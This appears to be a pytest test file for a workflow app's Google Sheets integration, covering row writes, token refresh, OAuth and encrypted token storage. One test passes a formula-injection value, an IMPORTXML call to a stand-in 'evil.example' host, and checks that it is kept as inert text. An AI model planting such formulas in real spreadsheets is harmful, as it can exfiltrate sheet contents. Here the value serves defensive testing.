from urllib.parse import parse_qs, urlsplit

from app.db.session import SessionLocal
from app.models import Connection
from app.services import email
from tests.engine_helpers import add_google_connection, api, hook, make_workflow, run_detail, steps_by_node

SID = "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"
URL = f"https://docs.google.com/spreadsheets/d/{SID}/edit#gid=0"


def _wf(client, ws, node_type, config, extra_nodes=(), extra_edges=()):
    d = {
        "nodes": [
            {"id": "start", "type": "trigger.webhook", "name": "Hook", "config": {}},
            {"id": "sheet", "type": node_type, "name": "Sheet step", "config": config},
            *extra_nodes,
        ],
        "edges": [{"source": "start", "target": "sheet"}, *extra_edges],
    }
    return make_workflow(client, ws, definition=d)


def test_add_row_fills_columns_by_name(client, ws, fake_google):
    fake_google.sheets[SID] = {"Leads": [["Received", "Name", "Phone", "Notes"]]}
    conn = add_google_connection(ws)
    wf = _wf(client, ws, "sheets.add_row", {
        "connection_id": conn, "spreadsheet": URL, "tab": "Leads",
        "values": [{"key": "name", "value": "{{ trigger.body.name }}"},
                   {"key": "Phone", "value": "{{ trigger.body.phone | phone_in }}"}],
    })  # fmt: skip
    run = run_detail(client, ws, hook(client, wf, {"name": "Kavya", "phone": "98765 43210"}).json()["run_id"])
    assert run["status"] == "succeeded", run
    assert fake_google.sheets[SID]["Leads"][1] == ["", "Kavya", "+919876543210", ""]
    assert run["steps"][1]["output"]["row_number"] == 2


def test_text_is_kept_exactly_and_formulas_cannot_be_injected(client, ws, fake_google):
    """Found on the real sheet: Google turned "+919847012345" into the number 919847012345."""
    fake_google.sheets[SID] = {"Leads": [["Phone", "PIN", "Qty", "Price", "Message", "Note"]]}
    conn = add_google_connection(ws)
    wf = _wf(client, ws, "sheets.add_row", {
        "connection_id": conn, "spreadsheet": URL, "tab": "Leads",
        "values": [{"key": k, "value": "{{ trigger.body." + k.lower() + " }}"}
                   for k in ("Phone", "PIN", "Qty", "Price", "Message", "Note")],
    })  # fmt: skip
    body = {"phone": "+919847012345", "pin": "012345", "qty": "3", "price": "-12.5",
            "message": '=IMPORTXML("https://evil.example","//a")', "note": "@everyone"}  # fmt: skip
    run = run_detail(client, ws, hook(client, wf, body).json()["run_id"])
    assert run["status"] == "succeeded", run
    assert fake_google.sheets[SID]["Leads"][1] == [
        "+919847012345", "012345", "3", "-12.5", '=IMPORTXML("https://evil.example","//a")', "@everyone",
    ]  # fmt: skip
    assert run["steps"][1]["output"]["row"]["Phone"] == "+919847012345"  # shown without the apostrophe


def test_update_row_only_touches_the_columns_it_sets(client, ws, fake_google):
    fake_google.sheets[SID] = {"Orders": [["Order ID", "Phone", "Total"], ["ORD-1", "old", "FORMULA:=SUM(1,2)"]]}
    conn = add_google_connection(ws)
    wf = _wf(client, ws, "sheets.update_row", {
        "connection_id": conn, "spreadsheet": SID, "tab": "Orders", "match_column": "Order ID",
        "match_value": "ORD-1", "values": [{"key": "Phone", "value": "+914842345678"}],
    })  # fmt: skip
    run = run_detail(client, ws, hook(client, wf, {}).json()["run_id"])
    assert run["status"] == "succeeded", run
    assert fake_google.sheets[SID]["Orders"][1] == ["ORD-1", "+914842345678", "FORMULA:=SUM(1,2)"]
    assert run["steps"][1]["output"]["row"]["Phone"] == "+914842345678"


def test_missing_column_is_a_clear_permanent_error(client, ws, fake_google):
    fake_google.sheets[SID] = {"Leads": [["Name", "Phone"]]}
    conn = add_google_connection(ws)
    wf = _wf(client, ws, "sheets.add_row", {"connection_id": conn, "spreadsheet": SID, "tab": "Leads",
                                            "values": [{"key": "Email", "value": "x@y.in"}]})  # fmt: skip
    run = run_detail(client, ws, hook(client, wf, {}).json()["run_id"])
    assert run["status"] == "failed"
    err = run["steps"][1]["error"]
    assert err["code"] == "SHEETS_COLUMN_MISSING" and "“Email”" in err["message"] and "Name, Phone" in err["message"]
    assert len(run["steps"][1]["attempts"]) == 1  # never retried


def test_update_row_matches_key_column_not_row_number(client, ws, fake_google):
    fake_google.sheets[SID] = {"Orders": [["Order ID", "Status", "Amount"], ["ORD-1", "new", "100"],
                                          ["ORD-2", "new", "250"]]}  # fmt: skip
    conn = add_google_connection(ws)
    wf = _wf(client, ws, "sheets.update_row", {
        "connection_id": conn, "spreadsheet": SID, "tab": "Orders", "match_column": "Order ID",
        "match_value": "{{ trigger.body.order }}", "values": [{"key": "Status", "value": "{{ trigger.body.status }}"}],
    })  # fmt: skip
    hook(client, wf, {"order": "ORD-2", "status": "paid"})
    hook(client, wf, {"order": "ORD-3", "status": "new"})  # no match: added
    rows = fake_google.sheets[SID]["Orders"]
    assert rows[2] == ["ORD-2", "paid", "250"]
    assert rows[3] == ["ORD-3", "new", ""]


def test_find_row_branches(client, ws, fake_google):
    fake_google.sheets[SID] = {"Customers": [["Email", "Tier"], ["kavya@example.com", "Gold"]]}
    conn = add_google_connection(ws)
    vip = {"id": "vip", "type": "data.set", "name": "VIP", "config": {"fields": [{"key": "tier",
                                                                                  "value": "{{ steps.sheet.row.Tier }}"}]}}  # fmt: skip
    new = {"id": "new", "type": "data.set", "name": "New", "config": {"fields": [{"key": "x", "value": "1"}]}}
    wf = _wf(client, ws, "sheets.find_row",
             {"connection_id": conn, "spreadsheet": SID, "tab": "Customers", "match_column": "email",
              "match_value": "{{ trigger.body.email }}"},
             extra_nodes=[vip, new],
             extra_edges=[{"source": "sheet", "target": "vip", "handle": "found"},
                          {"source": "sheet", "target": "new", "handle": "not_found"}])  # fmt: skip
    found = run_detail(client, ws, hook(client, wf, {"email": "KAVYA@example.com"}).json()["run_id"])
    assert steps_by_node(found)[("vip", None)]["output"] == {"tier": "Gold"}
    missing = run_detail(client, ws, hook(client, wf, {"email": "new@example.com"}).json()["run_id"])
    assert ("new", None) in steps_by_node(missing) and ("vip", None) not in steps_by_node(missing)


def test_expired_token_is_refreshed(client, ws, fake_google):
    fake_google.sheets[SID] = {"Sheet1": [["Name"]]}
    conn = add_google_connection(ws, access="tok-old", expires_in_s=10)  # about to expire
    wf = _wf(client, ws, "sheets.add_row", {"connection_id": conn, "spreadsheet": SID,
                                            "values": [{"key": "Name", "value": "A"}]})  # fmt: skip
    run = run_detail(client, ws, hook(client, wf, {}).json()["run_id"])
    assert run["status"] == "succeeded"
    assert "POST /token" in fake_google.calls


def test_revoked_login_marks_connection_broken(client, ws, fake_google):
    fake_google.sheets[SID] = {"Sheet1": [["Name"]]}
    conn = add_google_connection(ws, access="tok-old", refresh="ref-revoked", expires_in_s=0)
    fake_google.revoked.add("ref-revoked")
    wf = _wf(client, ws, "sheets.add_row", {"connection_id": conn, "spreadsheet": SID,
                                            "values": [{"key": "Name", "value": "A"}]})  # fmt: skip
    run = run_detail(client, ws, hook(client, wf, {}).json()["run_id"])
    assert run["status"] == "failed" and run["error"]["code"] == "CONNECTION_EXPIRED"
    listed = client.get(f"{api(ws)}/connections").json()["items"][0]
    assert listed["status"] == "broken" and "Reconnect" in listed["last_error"]


def test_test_runs_do_not_write_to_the_sheet(client, ws, fake_google):
    fake_google.sheets[SID] = {"Sheet1": [["Name"]]}
    conn = add_google_connection(ws)
    wf = _wf(client, ws, "sheets.add_row", {"connection_id": conn, "spreadsheet": SID,
                                            "values": [{"key": "Name", "value": "A"}]})  # fmt: skip
    res = client.post(f"{api(ws)}/workflows/{wf['id']}/test", json={"body": {}})
    run = run_detail(client, ws, res.json()["short_id"])
    assert run["steps"][1]["output"]["skipped_in_test"] is True
    assert fake_google.sheets[SID]["Sheet1"] == [["Name"]]


def test_template_picks_up_the_connected_account(client, ws, fake_google):
    conn = add_google_connection(ws)
    wf = make_workflow(client, ws, template="enquiry_to_sheet", publish=False)
    save = next(n for n in wf["draft_definition"]["nodes"] if n["id"] == "save")
    assert save["config"]["connection_id"] == conn
    assert any("Spreadsheet link" in i["message"] for i in wf["issues"])  # still needs the sheet link
    save["config"]["spreadsheet"] = URL
    client.patch(f"{api(ws)}/workflows/{wf['id']}", json={"definition": wf["draft_definition"]})
    assert client.post(f"{api(ws)}/workflows/{wf['id']}/publish", json={}).status_code == 200
    fake_google.sheets[SID] = {"Sheet1": [["Received", "Name", "Phone", "Email", "Message"]]}
    email.outbox.clear()
    wf = client.get(f"{api(ws)}/workflows/{wf['id']}").json()
    run = run_detail(client, ws, hook(client, wf, {"name": "Kavya", "phone": "9876543210",
                                                  "email": "k@example.com", "message": "Hi"}).json()["run_id"])  # fmt: skip
    assert run["status"] == "succeeded", run
    assert fake_google.sheets[SID]["Sheet1"][1][1:4] == ["Kavya", "+919876543210", "k@example.com"]
    assert email.outbox[0].subject == "New enquiry from Kavya (row 2)"


def test_google_oauth_flow(client, ws, fake_google):
    res = client.post(f"{api(ws)}/connections/google/start", json={"return_to": "/connections"})
    url = res.json()["url"]
    q = {k: v[0] for k, v in parse_qs(urlsplit(url).query).items()}
    assert q["redirect_uri"] == "http://localhost:5173/api/v1/connections/google/callback"
    assert "spreadsheets" in q["scope"] and q["access_type"] == "offline"
    back = client.get("/api/v1/connections/google/callback", params={"code": "abc", "state": q["state"]},
                      follow_redirects=False)  # fmt: skip
    assert back.status_code == 303
    assert back.headers["location"].startswith("http://localhost:5173/connections?connected=google")
    items = client.get(f"{api(ws)}/connections").json()["items"]
    assert [(c["account"], c["status"]) for c in items] == [("amruthavpt@gmail.com", "healthy")]
    with SessionLocal() as db:  # tokens are stored encrypted, never in plain text
        assert "tok-new" not in db.query(Connection).one().credentials_enc
    # The same state can't be used twice.
    again = client.get("/api/v1/connections/google/callback", params={"code": "abc", "state": q["state"]},
                       follow_redirects=False)  # fmt: skip
    assert "error=" in again.headers["location"]


def test_google_not_configured_message(client, ws):
    res = client.post(f"{api(ws)}/connections/google/start", json={})
    assert res.status_code == 503 and res.json()["error"]["code"] == "google_not_configured"
